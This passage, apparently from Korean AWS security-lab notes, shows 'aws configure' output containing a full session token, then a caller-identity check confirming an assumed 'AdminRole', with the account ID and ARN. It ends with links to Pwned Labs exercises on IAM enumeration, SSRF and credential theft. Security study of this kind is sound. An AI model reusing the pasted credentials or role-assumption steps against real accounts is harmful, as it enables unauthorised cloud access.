AWS Session Token [None]: FwoGZXIvYXdzEGwaDPkUOMxI/053CK8cliKoAYdOZqbFWcEmXEPFih03LBUd2YztgFRmJqcy0yFD8wflldWLMFjw6mXyUVgsY45d2beoN7tDBitkZvbfDX6J7s6XH1fTabDWdlCHKsXellqRx/PZpSXNCw5a5bp8y8KS/0aiHn3wLcX2Jb1WNQWEXk0LHJAU7nxV9q6SSffFNzHyEwcC2yfE9V703zz4DzmPoW+3U+ZsziE2RovtprPD5O4+gFxGNvB5Cyiru8bXBjItH4y89UfgY0bj09x0WpAPcIGg6F7QTEmB+37GKoN0DiEnbpx4lT8hcMaGLeme
Default region name [None]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n
```

- `aws sts get-caller-identity`를 다시 실행하여 `AdminRole`로 역할이 성공적으로 전환되었음을 확인

```json
{
  "UserId": "AROARSCCN4A34V23XHK6I:test",
  "Account": "107513503799",
  "Arn": "arn:aws:sts::107513503799:assumed-role/AdminRole/test"
}
```

###

## References

- [AWS 소개](https://aws.amazon.com/ko/about-aws/)
- [AWS Command Line Interface이란 무엇인가요? - AWS Command Line Interface](https://docs.aws.amazon.com/ko_kr/cli/latest/userguide/cli-chap-welcome.html)
- [\[AWS\] 📚 IAM 개념 원리 & IAM 계정 · 정책 생성하기](https://inpa.tistory.com/entry/AWS-%F0%9F%93%9A-IAM-%EA%B0%9C%EB%85%90-%EC%9B%90%EB%A6%ACuser-group-policy-role-IAM-%EA%B3%84%EC%A0%95-%EC%A0%95%EC%B1%85-%EC%83%9D%EC%84%B1)
- [Intro To Aws Iam Enumeration - Pwned Labs](https://app.pwnedlabs.io/labs/intro-to-aws-iam-enumeration)
- [\[AWS\] 📚 EC2 개념 원리 & 사용 세팅 💯 총정리 (Instance / EBS / AMI)](https://inpa.tistory.com/entry/AWS-%F0%9F%93%9A-EC2-%EA%B0%9C%EB%85%90-%EC%82%AC%EC%9A%A9-%EA%B5%AC%EC%B6%95-%EC%84%B8%ED%8C%85-%F0%9F%92%AF-%EC%A0%95%EB%A6%AC-%EC%9D%B8%EC%8A%A4%ED%84%B4%EC%8A%A4-EBS-AMI)
- [AWS 의 IMDS 란?](https://velog.io/@oyhskw/AWS-%EC%9D%98-IMDS-%EB%9E%80)
- [AWS Access Keys - A Reference](https://www.nojones.net/blog/aws-access-keys-a-reference/)
- [SSRF to Pwned - Pwned Labs](https://app.pwnedlabs.io/labs/ssrf-to-pwned)
- [Path Traversal to AWS credentials to S3 - Pwned Labs](https://app.pwnedlabs.io/labs/path-traversal-to-aws-credentials-to-s3)
- [\[AWS\] 📚 S3 개념 & 버킷 · 권한 설정 방법](https://inpa.tistory.com/entry/AWS-%F0%9F%93%9A-S3-%EB%B2%84%ED%82%B7-%EC%83%9D%EC%84%B1-%EC%82%AC%EC%9A%A9%EB%B2%95-%EC%8B%A4%EC%A0%84-%EA%B5%AC%EC%B6%95)
- [Aws S3 Enumeration Basics - Pwned Labs](https://app.pwnedlabs.io/labs/aws-s3-enumeration-basics)
-
- [Breach In The Cloud - Pwned Labs](https://app.pwnedlabs.io/labs/breach-in-the-cloud)
